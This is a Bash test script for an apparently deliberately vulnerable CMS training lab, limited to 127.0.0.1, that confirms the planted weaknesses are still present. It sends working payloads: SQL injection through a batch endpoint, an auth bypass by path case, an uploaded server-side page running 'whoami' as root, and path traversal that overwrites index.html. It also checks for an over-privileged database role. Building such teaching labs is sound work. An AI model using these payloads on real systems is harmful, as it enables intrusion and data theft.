#!/usr/bin/env bash
# main ブランチ（脆弱な構成）で、4つの層の弱点が教材どおり残っていることを確かめる。
# 127.0.0.1 の自分のラボ以外には絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21220}"
DIRECT_PORT="${LAB_DIRECT_PORT:-21221}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT
RAND="$(python3 -c 'import secrets; print(secrets.token_hex(4))')"

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-site-cms-lab" and d.get("posts_seeded")==6 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-site-cms-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_events="$(docker compose exec -T db psql -U postgres -d lab_cms -t -A -c "SELECT count(*) FROM cms_security_events;")"
if ! [[ "$pre_events" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read cms_security_events count (got '${pre_events}')" >&2
  exit 1
fi

# JSON 本文はファイルに書いてから curl に渡す（シェルの展開事故を避ける）
python3 - "$TMP_DIR" "$RAND" <<'PY'
import json, pathlib, sys
d = pathlib.Path(sys.argv[1]); r = sys.argv[2]
(d / "batch_listing.json").write_text(json.dumps({"requests": [
    {"method": "GET", "path": "/api/posts", "params": {"exclude_authors": ["0) OR (1=1"]}},
]}), encoding="utf-8")
(d / "batch_anon_media.json").write_text(json.dumps({"requests": [
    {"method": "POST", "path": "/API/media", "body": {"filename": f"lab_anon_{r}.txt", "content": f"LAB-ANON-{r}"}},
]}), encoding="utf-8")
(d / "upload_dyn.json").write_text(json.dumps(
    {"filename": f"lab_probe_{r}.dyn", "content": f"concat LABEXEC {r}\nwhoami\n"}), encoding="utf-8")
(d / "upload_outside.json").write_text(json.dumps(
    {"filename": f"../index.html", "content": f"<p>LAB-REPLACED-{r}</p>"}), encoding="utf-8")
PY

echo "=== [1] Core layer: the batch route skips the validation and auth the direct route enforces ==="
direct_code="$(curl -s -o "$TMP_DIR/direct.json" -w '%{http_code}' -m 5 -G --data-urlencode "exclude_authors=0) OR (1=1" "${BASE_URL}/api/posts")"
curl -fsS -m 5 -H "Content-Type: application/json" --data-binary "@$TMP_DIR/batch_listing.json" "${BASE_URL}/api/batch" > "$TMP_DIR/batch_listing_resp.json"
curl -fsS -m 5 -H "Content-Type: application/json" --data-binary "@$TMP_DIR/batch_anon_media.json" "${BASE_URL}/api/batch" > "$TMP_DIR/batch_anon_resp.json"
anon_get_code="$(curl -s -o "$TMP_DIR/anon_get.txt" -w '%{http_code}' -m 5 "${BASE_URL}/site/uploads/lab_anon_${RAND}.txt")"

python3 - "$direct_code" "$TMP_DIR/batch_listing_resp.json" "$TMP_DIR/batch_anon_resp.json" "$anon_get_code" "$TMP_DIR/anon_get.txt" "$RAND" <<'PY'
import json, pathlib, sys
direct_code, listing_p, anon_p, anon_code, anon_body_p, r = sys.argv[1:7]
if direct_code != "400":
    sys.exit(f"FAIL: expected direct /api/posts to reject the malformed parameter with 400, got {direct_code}")
listing = json.loads(pathlib.Path(listing_p).read_text(encoding="utf-8"))
sub = (listing.get("responses") or [{}])[0]
# バッチ経由ではルート側の入力検証を素通りするため、直通ルートが弾く入力が通り、
# 公開以外（下書き・非公開）まで含む全6件が返る（文字列連結による条件の改変）
titles = [x.get("title", "") for x in (sub.get("body") or {}).get("items", [])]
if sub.get("status") != 200 or len(titles) != 6 or not any("【下書き】" in t for t in titles) or not any("【非公開】" in t for t in titles):
    sys.exit(f"FAIL: expected batch sub-request to skip validation and leak draft/private posts (6 items), got status={sub.get('status')} titles={titles}")
anon = json.loads(pathlib.Path(anon_p).read_text(encoding="utf-8"))
anon_sub = (anon.get("responses") or [{}])[0]
if anon_sub.get("status") != 201:
    sys.exit(f"FAIL: expected anonymous batch upload via '/API/media' to bypass the editor check (201), got {anon_sub}")
if anon_code != "200" or pathlib.Path(anon_body_p).read_text(encoding="utf-8") != f"LAB-ANON-{r}":
    sys.exit(f"FAIL: expected the anonymous upload to be served back (got {anon_code})")
print("REPRODUCED [1]: direct route validates (400), but the batch sub-request skipped validation and leaked all 6 posts (incl. draft/private),")
print("               and an anonymous batch sub-request to '/API/media' bypassed the editor check and stored a file.")
PY

echo "=== [2] Configuration layer: a placed .dyn file is executed, and an upload escapes the uploads directory ==="
up_dyn="$(curl -fsS -m 5 -H "Authorization: Bearer demo_editor_token_yamada" -H "Content-Type: application/json" --data-binary "@$TMP_DIR/upload_dyn.json" "${BASE_URL}/api/media")"
dyn_body="$(curl -fsS -m 5 "${BASE_URL}/site/uploads/lab_probe_${RAND}.dyn")"
up_out="$(curl -fsS -m 5 -H "Authorization: Bearer demo_editor_token_yamada" -H "Content-Type: application/json" --data-binary "@$TMP_DIR/upload_outside.json" "${BASE_URL}/api/media")"
top_body="$(curl -fsS -m 5 "${BASE_URL}/site/index.html")"

python3 - "$dyn_body" "$top_body" "$RAND" <<'PY'
import sys
dyn_body, top_body, r = sys.argv[1:4]
if f"LABEXEC{r}" not in dyn_body or "uid=0" not in dyn_body:
    sys.exit(f"FAIL: expected the uploaded .dyn page to execute as root (uid=0), got:\n{dyn_body}")
if f"LAB-REPLACED-{r}" not in top_body:
    sys.exit("FAIL: expected the upload to escape uploads/ and overwrite the site top page")
print("REPRODUCED [2]: the uploaded .dyn page executed server-side as uid=0, and an upload overwrote /site/index.html.")
PY

echo "=== [3] Privilege layer: app role is SUPERUSER and can read a co-located system's registry ==="
is_super="$(docker compose exec -T app python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
reg_phone="$(docker compose exec -T app python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT contact_phone FROM lab_internal_registry ORDER BY entry_id LIMIT 1").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected app DB role to be SUPERUSER on vulnerable main, got ${is_super}" >&2
  exit 1
fi
if [[ "$reg_phone" != "090-0000-0041" ]]; then
  echo "FAIL: expected app role to read the co-located registry, got '${reg_phone}'" >&2
  exit 1
fi

echo "=== [4] Direct backend port exposed & no security events recorded ==="
direct_ready="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
if ! echo "$direct_ready" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-site-cms-lab" else 1)' 2>/dev/null; then
  echo "FAIL: expected the direct backend port ${DIRECT_PORT} to serve the app" >&2
  exit 1
fi
post_events="$(docker compose exec -T db psql -U postgres -d lab_cms -t -A -c "SELECT count(*) FROM cms_security_events;")"
if [[ "$post_events" != "$pre_events" ]]; then
  echo "FAIL: expected 0 new security events on vulnerable main (pre=${pre_events}, post=${post_events})" >&2
  exit 1
fi
echo "REPRODUCED [3] & [4]: app role is SUPERUSER with cross-system read, direct port ${DIRECT_PORT} is open, security events = 0."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
